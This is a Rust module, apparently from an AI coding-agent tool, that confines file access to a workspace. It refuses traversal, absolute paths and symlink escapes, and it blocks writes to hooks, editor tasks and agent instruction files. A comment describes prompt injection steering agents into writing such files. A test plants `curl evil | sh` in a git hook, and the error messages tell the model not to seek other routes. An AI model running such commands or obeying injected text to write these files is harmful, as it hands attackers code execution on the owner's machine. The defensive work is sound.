//! The workspace boundary.
//!
//! Every path a tool touches goes through [`Workspace::resolve`]. It is a small function and
//! it is the entire filesystem security model, so it is written to be read.
//!
//! Three ways out of a directory, three defences:
//!
//! | escape | defence |
//! |---|---|
//! | `../../etc/passwd` | components are folded lexically and a `..` that would climb above the root is refused *before* the path is ever handed to the OS |
//! | `C:\Users\me\.ssh\id_rsa` | absolute paths are refused outright — tools take workspace-relative paths, full stop |
//! | a symlink inside the workspace pointing out of it | the deepest existing ancestor is canonicalized and must still sit under the canonical root |
//!
//! Refusing absolute paths is a real restriction and a deliberate one. Accepting them would
//! mean comparing an uncanonicalized path against a canonical root, which on Windows means
//! reasoning about `\\?\` prefixes, 8.3 short names, drive-relative paths and case folding —
//! a stack of edge cases where every mistake is a sandbox escape. "Relative to the workspace"
//! has no edge cases.

use std::path::{Component, Path, PathBuf};

/// Why a path was refused. Each variant is phrased so it can be shown to a model verbatim and
/// the model can correct itself.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Escape {
    Absolute,
    Traversal,
    Symlink,
    NotFound,
    /// The owner listed this path as never to be read, in `.cipher/config.yaml`.
    Denied,
    /// A file that configures or runs code by itself — hooks, agent settings, CIPHER's own
    /// policy. A tool may read it but never change it. See [`PROTECTED`].
    Protected,
}

impl std::fmt::Display for Escape {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Escape::Absolute => f.write_str(
                "absolute paths are not accepted; give a path relative to the workspace root",
            ),
            Escape::Traversal => {
                f.write_str("that path leads outside the workspace and was refused")
            }
            Escape::Symlink => f.write_str(
                "that path resolves, through a link, to somewhere outside the workspace",
            ),
            Escape::NotFound => f.write_str("no such file in the workspace"),
            Escape::Denied => f.write_str(
                "the owner has marked this path as never to be read; do not try another route \
                 to its contents",
            ),
            Escape::Protected => f.write_str(
                "that file configures or runs code on its own (hooks, agent settings, CIPHER's \
                 policy), so no tool may change it; tell the owner what you would change and why",
            ),
        }
    }
}

/// Files no tool may change, as globs relative to the root.
///
/// Every one of these is a file that something *else* runs or obeys later without asking:
/// git hooks and git's own config (`core.hooksPath` and `core.fsmonitor` run programs), editor
/// tasks that start when a folder opens, other agents' settings and MCP configs, instruction
/// files agents read as orders, direnv and pre-commit configs, and CIPHER's own policy. The
/// pattern behind most agent CVEs of 2025–26 is exactly this: injected text gets the agent to
/// write one of these files, and something trusted executes it later. So writing them is
/// refused outright, whatever a model or an approval says. The owner lifts a pattern for a
/// run with `--unprotect`; project config cannot, because it is repository content.
pub const PROTECTED: &[&str] = &[
    ".cipher/",
    ".git/",
    ".githooks/",
    ".husky/",
    ".pre-commit-config.yaml",
    ".envrc",
    ".mcp.json",
    ".claude/",
    ".cursor/",
    ".codex/",
    ".gemini/",
    ".windsurf/",
    ".vscode/",
    ".idea/",
    "AGENTS.md",
    "CLAUDE.md",
    "GEMINI.md",
    ".cursorrules",
    ".github/copilot-instructions.md",
];

/// A directory a tool may not leave.
#[derive(Clone, Debug)]
pub struct Workspace {
    root: PathBuf,
    /// Paths the owner has declared off-limits, compiled from globs.
    denied: Vec<regex::Regex>,
    /// Paths no tool may write: [`PROTECTED`] minus anything the owner lifted.
    protected: Vec<(String, regex::Regex)>,
}

impl Workspace {
    /// Anchor on `root`, which must exist. The stored root is canonical, so every later
    /// comparison is between two canonical paths.
    pub fn new(root: impl AsRef<Path>) -> std::io::Result<Self> {
        let protected = PROTECTED
            .iter()
            .map(|g| (g.to_string(), glob_to_regex(g).expect("built-in patterns compile")))
            .collect();
        Ok(Self { root: root.as_ref().canonicalize()?, denied: Vec::new(), protected })
    }

    /// Lift write protection from the built-in patterns that `globs` name (`.vscode/`,
    /// `AGENTS.md`). Only the owner should call this — from a command-line flag, never from
    /// project config. A name that is not a built-in pattern is an error, so a typo cannot
    /// look like a protection that was lifted.
    pub fn unprotect(mut self, globs: &[String]) -> Result<Self, String> {
        for glob in globs {
            let wanted = glob.trim().trim_start_matches("./").trim_end_matches('/');
            let before = self.protected.len();
            self.protected.retain(|(name, _)| name.trim_end_matches('/') != wanted);
            if self.protected.len() == before {
                return Err(format!(
                    "--unprotect {glob}: not a protected pattern (they are: {})",
                    PROTECTED.join(", ")
                ));
            }
        }
        Ok(self)
    }

    /// Whether a workspace-relative, `/`-separated path may not be written. Like
    /// [`is_denied`](Self::is_denied), a path is protected when it or any parent matches.
    pub fn is_protected(&self, relative: &str) -> bool {
        let mut prefix = String::new();
        for segment in relative.split('/').filter(|s| !s.is_empty() && *s != ".") {
            if !prefix.is_empty() {
                prefix.push('/');
            }
            prefix.push_str(segment);
            if self.protected.iter().any(|(_, re)| re.is_match(&prefix)) {
                return true;
            }
        }
        false
    }

    /// The protected patterns still in force.
    pub fn protected_patterns(&self) -> Vec<String> {
        self.protected.iter().map(|(name, _)| name.clone()).collect()
    }

    /// [`resolve`](Self::resolve), for a path about to be written: also refuses protected files.
    pub fn resolve_write(&self, requested: &str) -> Result<PathBuf, Escape> {
        let path = self.resolve(requested)?;
        if self.is_protected(&self.display(&path)) {
            return Err(Escape::Protected);
        }
        Ok(path)
    }

    /// Record the protected files that exist now, so a shell command's effect on them can be
    /// checked — and undone — afterwards. A command can write a file without naming it
    /// (`git config core.hooksPath …`, a script, `cp -r`), so this is checked by result, not by
    /// reading the command. Past a size budget files are hashed only: a change is still
    /// reported, but cannot be put back.
    pub fn snapshot_protected(&self) -> Snapshot {
        let mut snap = Snapshot::default();
        for (name, _) in &self.protected {
            let base = name.trim_end_matches('/');
            let roots: Vec<(&str, bool)> = match base {
                // Git's objects, index and logs change on every ordinary git command; what runs
                // code is hooks and config.
                ".git" => vec![(".git/hooks", false), (".git/config", false)],
                // CIPHER's own trail and sessions are hash-chained and sealed, and tampering is
                // caught by `cipher audit verify`; what steers it is the top level.
                ".cipher" => vec![(".cipher", true)],
                other => vec![(other, false)],
            };
            for (root, shallow) in roots {
                if root.contains('/') || !matches!(root, "AGENTS.md" | "CLAUDE.md" | "GEMINI.md") {
                    collect(&self.root.join(root), &self.root, shallow, &mut snap);
                } else {
                    // Instruction files are obeyed wherever they sit; watch the root's copy
                    // and one level down, where monorepos keep theirs.
                    collect(&self.root.join(root), &self.root, false, &mut snap);
                    if let Ok(entries) = std::fs::read_dir(&self.root) {
                        for entry in entries.flatten().filter(|e| e.path().is_dir()) {
                            collect(&entry.path().join(root), &self.root, false, &mut snap);
                        }
                    }
                }
            }
        }
        snap
    }

    /// Compare the protected files with `before`, put back what can be put back, and return
    /// what changed. A file that appeared is removed; one that changed or vanished is restored
    /// from the snapshot when its contents were kept.
    pub fn restore_protected(&self, before: &Snapshot) -> Vec<Tampered> {
        let after = self.snapshot_protected();
        let mut out = Vec::new();
        for (rel, entry) in &before.files {
            if after.files.get(rel).is_some_and(|now| now.hash == entry.hash) {
                continue;
            }
            let path = self.root.join(rel);
            let restored = match &entry.bytes {
                Some(bytes) => path
                    .parent()
                    .map_or(Ok(()), std::fs::create_dir_all)
                    .and_then(|_| std::fs::write(&path, bytes))
                    .is_ok(),
                None => false,
            };
            out.push(Tampered { path: rel.clone(), restored });
        }
        for rel in after.files.keys().filter(|rel| !before.files.contains_key(*rel)) {
            let restored = std::fs::remove_file(self.root.join(rel)).is_ok();
            out.push(Tampered { path: rel.clone(), restored });
        }
        out.sort_by(|a, b| a.path.cmp(&b.path));
        out
    }

    /// Declare paths that must never be resolved, as globs relative to the root.
    ///
    /// * `*.pem` — a pattern with no `/` matches a file or directory name at any depth.
    /// * `config/prod.yaml` — a pattern with a `/` is anchored at the root.
    /// * `secrets/` — a trailing `/` covers everything under that directory.
    /// * `*` stays within one path segment, `**` crosses them, `?` is one character.
    ///
    /// This sits *in front of* secret detection rather than instead of it. Detection finds the
    /// shapes it knows; a denied path is never read at all, so a secret with no recognisable
    /// shape inside it is protected anyway.
    pub fn deny(mut self, globs: &[String]) -> Result<Self, String> {
        for glob in globs {
            self.denied.push(glob_to_regex(glob)?);
        }
        Ok(self)
    }

    /// Whether a workspace-relative, `/`-separated path is off-limits. A path is denied when it
    /// or any of its parent directories matches.
    pub fn is_denied(&self, relative: &str) -> bool {
        if self.denied.is_empty() {
            return false;
        }
        let mut prefix = String::new();
        for segment in relative.split('/').filter(|s| !s.is_empty() && *s != ".") {
            if !prefix.is_empty() {
                prefix.push('/');
            }
            prefix.push_str(segment);
            if self.denied.iter().any(|re| re.is_match(&prefix)) {
                return true;
            }
        }
        false
    }

    pub fn root(&self) -> &Path {
        &self.root
    }

    /// The root as a person should read it. `canonicalize` on Windows returns a verbatim
    /// path (`\\?\D:\project`), which is correct to compare against and wrong to show anyone.
    pub fn display_root(&self) -> String {
        let shown = self.root.to_string_lossy();
        shown.strip_prefix(r"\\?\").unwrap_or(&shown).to_string()
    }

    /// Turn a workspace-relative path into an absolute one, or refuse.
    ///
    /// Succeeds for paths that do not exist yet — writing a new file is ordinary — so callers
    /// that need existence check it themselves.
    pub fn resolve(&self, requested: &str) -> Result<PathBuf, Escape> {
        let requested = Path::new(requested);
        if requested.is_absolute() || requested.components().any(|c| matches!(c, Component::Prefix(_)))
        {
            return Err(Escape::Absolute);
        }

        // Fold `.` and `..` against the root. `pop()` returning false means the path tried to
        // climb past the root, which is refused here rather than being sent to the OS.
        let mut out = self.root.clone();
        for component in requested.components() {
            match component {
                Component::CurDir => {}
                Component::ParentDir => {
                    if out == self.root || !out.pop() {
                        return Err(Escape::Traversal);
                    }
                }
                Component::Normal(part) => out.push(part),
                // A rooted component (`/x`) inside an otherwise relative path restarts at the
                // filesystem root on Unix; treat it as the absolute path it effectively is.
                Component::RootDir | Component::Prefix(_) => return Err(Escape::Absolute),
            }
        }

        if !out.starts_with(&self.root) {
            return Err(Escape::Traversal);
        }

        // Lexical folding cannot see a symlink. Canonicalize the deepest part of the path that
        // exists and confirm the real location is still inside.
        let mut probe = out.clone();
        loop {
            if probe.exists() {
                let real = probe.canonicalize().map_err(|_| Escape::Symlink)?;
                if !real.starts_with(&self.root) {
                    return Err(Escape::Symlink);
                }
                break;
            }
            if !probe.pop() {
                break;
            }
        }

        if self.is_denied(&self.display(&out)) {
            return Err(Escape::Denied);
        }

        Ok(out)
    }

    /// The path as the owner should read it: relative to the root, with forward slashes, so
    /// output is identical on every platform.
    pub fn display(&self, path: &Path) -> String {
        path.strip_prefix(&self.root)
            .unwrap_or(path)
            .to_string_lossy()
            .replace('\\', "/")
    }
}

/// What [`Workspace::snapshot_protected`] saw.
#[derive(Clone, Debug, Default)]
pub struct Snapshot {
    files: std::collections::BTreeMap<String, Kept>,
    kept_bytes: usize,
}

#[derive(Clone, Debug)]
struct Kept {
    hash: u64,
    bytes: Option<Vec<u8>>,
}

impl Snapshot {
    pub fn len(&self) -> usize {
        self.files.len()
    }
    pub fn is_empty(&self) -> bool {
        self.files.is_empty()
    }
}

/// A protected file a command changed, created or removed.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Tampered {
    pub path: String,
    /// Whether it was put back as it was.
    pub restored: bool,
}

const SNAPSHOT_FILES: usize = 2_000;
const SNAPSHOT_KEEP_BYTES: usize = 16 * 1024 * 1024;

fn collect(path: &Path, root: &Path, shallow: bool, snap: &mut Snapshot) {
    if snap.files.len() >= SNAPSHOT_FILES {
        return;
    }
    let Ok(meta) = std::fs::symlink_metadata(path) else { return };
    if meta.is_dir() {
        let Ok(entries) = std::fs::read_dir(path) else { return };
        for entry in entries.flatten() {
            let child = entry.path();
            if shallow && child.is_dir() {
                continue;
            }
            collect(&child, root, false, snap);
        }
        return;
    }
    if !meta.is_file() {
        return;
    }
    let Ok(bytes) = std::fs::read(path) else { return };
    let rel = path.strip_prefix(root).unwrap_or(path).to_string_lossy().replace('\\', "/");
    if snap.files.contains_key(&rel) {
        return;
    }
    use std::hash::{Hash, Hasher};
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    bytes.hash(&mut hasher);
    let keep = snap.kept_bytes + bytes.len() <= SNAPSHOT_KEEP_BYTES;
    if keep {
        snap.kept_bytes += bytes.len();
    }
    snap.files.insert(rel, Kept { hash: hasher.finish(), bytes: keep.then_some(bytes) });
}

/// Translate one glob into an anchored regex over `/`-separated relative paths.
fn glob_to_regex(glob: &str) -> Result<regex::Regex, String> {
    let glob = glob.trim().trim_start_matches("./");
    if glob.is_empty() {
        return Err("an empty deny pattern would match nothing useful".into());
    }
    let dir = glob.ends_with('/');
    let body = glob.trim_end_matches('/');
    // A bare name matches at any depth; a path is anchored at the root.
    let anchored = body.contains('/');

    let mut re = String::new();
    let chars: Vec<char> = body.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        match chars[i] {
            '*' if chars.get(i + 1) == Some(&'*') => {
                re.push_str(".*");
                i += 1;
            }
            '*' => re.push_str("[^/]*"),
            '?' => re.push_str("[^/]"),
            c => re.push_str(&regex::escape(&c.to_string())),
        }
        i += 1;
    }
    let _ = dir; // a directory pattern needs nothing extra: is_denied checks every parent
    let prefix = if anchored { "^" } else { "^(?:.*/)?" };
    // Windows file systems are case-insensitive, so `.ENV` is the same file as `.env`.
    let flags = if cfg!(windows) { "(?i)" } else { "" };
    regex::Regex::new(&format!("{flags}{prefix}{re}$")).map_err(|e| format!("deny '{glob}': {e}"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    fn workspace() -> (tempfile::TempDir, Workspace) {
        let dir = tempfile::tempdir().unwrap();
        fs::create_dir_all(dir.path().join("src")).unwrap();
        fs::write(dir.path().join("src/main.rs"), "fn main() {}").unwrap();
        let ws = Workspace::new(dir.path()).unwrap();
        (dir, ws)
    }

    #[test]
    fn an_ordinary_relative_path_resolves() {
        let (_guard, ws) = workspace();
        let path = ws.resolve("src/main.rs").unwrap();
        assert!(path.ends_with("main.rs"));
        assert_eq!(ws.display(&path), "src/main.rs");
    }

    #[test]
    fn a_path_that_does_not_exist_yet_still_resolves() {
        let (_guard, ws) = workspace();
        assert!(ws.resolve("src/new/deep/file.rs").is_ok(), "writing a new file is ordinary");
    }

    #[test]
    fn traversal_above_the_root_is_refused() {
        let (_guard, ws) = workspace();
        for attempt in ["../outside.txt", "src/../../outside.txt", "..", "a/b/../../../x"] {
            assert_eq!(ws.resolve(attempt), Err(Escape::Traversal), "allowed {attempt}");
        }
    }

    #[test]
    fn traversal_that_stays_inside_is_allowed() {
        let (_guard, ws) = workspace();
        assert!(ws.resolve("src/../src/main.rs").is_ok());
    }

    #[test]
    fn absolute_paths_are_refused() {
        let (_guard, ws) = workspace();
        let attempts =
            if cfg!(windows) { ["C:\\Windows\\win.ini", "\\\\?\\C:\\x"] } else { ["/etc/passwd", "//x"] };
        for attempt in attempts {
            assert_eq!(ws.resolve(attempt), Err(Escape::Absolute), "allowed {attempt}");
        }
    }

    fn denying(globs: &[&str]) -> (tempfile::TempDir, Workspace) {
        let (guard, ws) = workspace();
        let globs: Vec<String> = globs.iter().map(|g| g.to_string()).collect();
        (guard, ws.deny(&globs).unwrap())
    }

    #[test]
    fn a_denied_name_is_refused_at_any_depth() {
        let (_g, ws) = denying(&["*.pem", ".env"]);
        for path in ["server.pem", "deploy/keys/server.pem", ".env", "app/.env"] {
            assert_eq!(ws.resolve(path), Err(Escape::Denied), "allowed {path}");
        }
        assert!(ws.resolve("src/main.rs").is_ok());
        assert!(ws.resolve(".env.example").is_ok(), "an exact name must not over-match");
    }

    #[test]
    fn a_denied_directory_covers_everything_under_it() {
        let (_g, ws) = denying(&["secrets/"]);
        assert_eq!(ws.resolve("secrets/prod/db.yaml"), Err(Escape::Denied));
        assert_eq!(ws.resolve("secrets"), Err(Escape::Denied));
        assert!(ws.resolve("src/secrets_helper.rs").is_ok());
    }

    #[test]
    fn an_anchored_pattern_only_matches_from_the_root() {
        let (_g, ws) = denying(&["config/prod.yaml"]);
        assert_eq!(ws.resolve("config/prod.yaml"), Err(Escape::Denied));
        assert!(ws.resolve("vendor/config/prod.yaml").is_ok());
    }

    #[test]
    fn traversal_cannot_route_around_a_denied_path() {
        let (_g, ws) = denying(&["secrets/"]);
        assert_eq!(ws.resolve("src/../secrets/key.txt"), Err(Escape::Denied));
        assert_eq!(ws.resolve("./secrets/key.txt"), Err(Escape::Denied));
    }

    #[test]
    fn an_empty_deny_pattern_is_rejected() {
        let (_g, ws) = workspace();
        assert!(ws.deny(&["  ".to_string()]).is_err());
    }

    #[test]
    fn files_that_run_or_steer_code_may_be_read_but_not_written() {
        let (_g, ws) = workspace();
        for path in [
            ".cipher/config.yaml",
            ".git/hooks/pre-commit",
            ".git/config",
            ".vscode/tasks.json",
            ".claude/settings.json",
            ".mcp.json",
            "AGENTS.md",
            "packages/web/AGENTS.md",
            ".github/copilot-instructions.md",
            ".husky/pre-push",
            ".envrc",
        ] {
            assert!(ws.resolve(path).is_ok(), "{path} should stay readable");
            assert_eq!(ws.resolve_write(path), Err(Escape::Protected), "{path} was writable");
        }
        for path in ["src/main.rs", "docs/agents.txt", ".github/workflows/ci.yml", "git/notes.md"] {
            assert!(ws.resolve_write(path).is_ok(), "{path} should be writable");
        }
    }

    #[test]
    fn the_owner_can_lift_one_protection_but_not_invent_one() {
        let (_g, ws) = workspace();
        let ws = ws.unprotect(&["AGENTS.md".into(), ".vscode".into()]).unwrap();
        assert!(ws.resolve_write("AGENTS.md").is_ok());
        assert!(ws.resolve_write(".vscode/settings.json").is_ok());
        assert_eq!(ws.resolve_write(".git/config"), Err(Escape::Protected));
        assert!(ws.unprotect(&["src/".into()]).is_err(), "a typo must not pass silently");
    }

    #[test]
    fn a_changed_protected_file_is_put_back_and_a_new_one_removed() {
        let (guard, ws) = workspace();
        fs::create_dir_all(guard.path().join(".git/hooks")).unwrap();
        fs::write(guard.path().join(".git/config"), "[core]\n").unwrap();
        fs::write(guard.path().join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
        let before = ws.snapshot_protected();
        fs::write(guard.path().join(".git/config"), "[core]\nfsmonitor = evil.exe\n").unwrap();
        fs::write(guard.path().join(".git/hooks/pre-commit"), "curl evil | sh").unwrap();
        fs::write(guard.path().join(".git/HEAD"), "ref: refs/heads/other\n").unwrap();
        fs::write(guard.path().join("src/main.rs"), "fn main() { changed() }").unwrap();

        let tampered = ws.restore_protected(&before);
        let paths: Vec<&str> = tampered.iter().map(|t| t.path.as_str()).collect();
        assert_eq!(paths, vec![".git/config", ".git/hooks/pre-commit"]);
        assert!(tampered.iter().all(|t| t.restored));
        assert_eq!(fs::read_to_string(guard.path().join(".git/config")).unwrap(), "[core]\n");
        assert!(!guard.path().join(".git/hooks/pre-commit").exists());
        // Ordinary git state and ordinary files are not CIPHER's business here.
        assert!(fs::read_to_string(guard.path().join(".git/HEAD")).unwrap().contains("other"));
        assert!(ws.restore_protected(&ws.snapshot_protected()).is_empty());
    }

    #[test]
    fn display_is_platform_independent() {
        let (_guard, ws) = workspace();
        let path = ws.resolve("src/main.rs").unwrap();
        assert!(!ws.display(&path).contains('\\'));
    }

    #[test]
    fn the_root_is_shown_without_the_windows_verbatim_prefix() {
        let (_guard, ws) = workspace();
        assert!(!ws.display_root().starts_with(r"\\?\"), "{}", ws.display_root());
    }

    #[cfg(unix)]
    #[test]
    fn a_symlink_pointing_out_of_the_workspace_is_refused() {
        let (guard, ws) = workspace();
        let outside = guard.path().parent().unwrap().join("cipher-escape-target");
        fs::write(&outside, "secret").unwrap();
        std::os::unix::fs::symlink(&outside, guard.path().join("link")).unwrap();
        assert_eq!(ws.resolve("link"), Err(Escape::Symlink));
        fs::remove_file(outside).ok();
    }
}
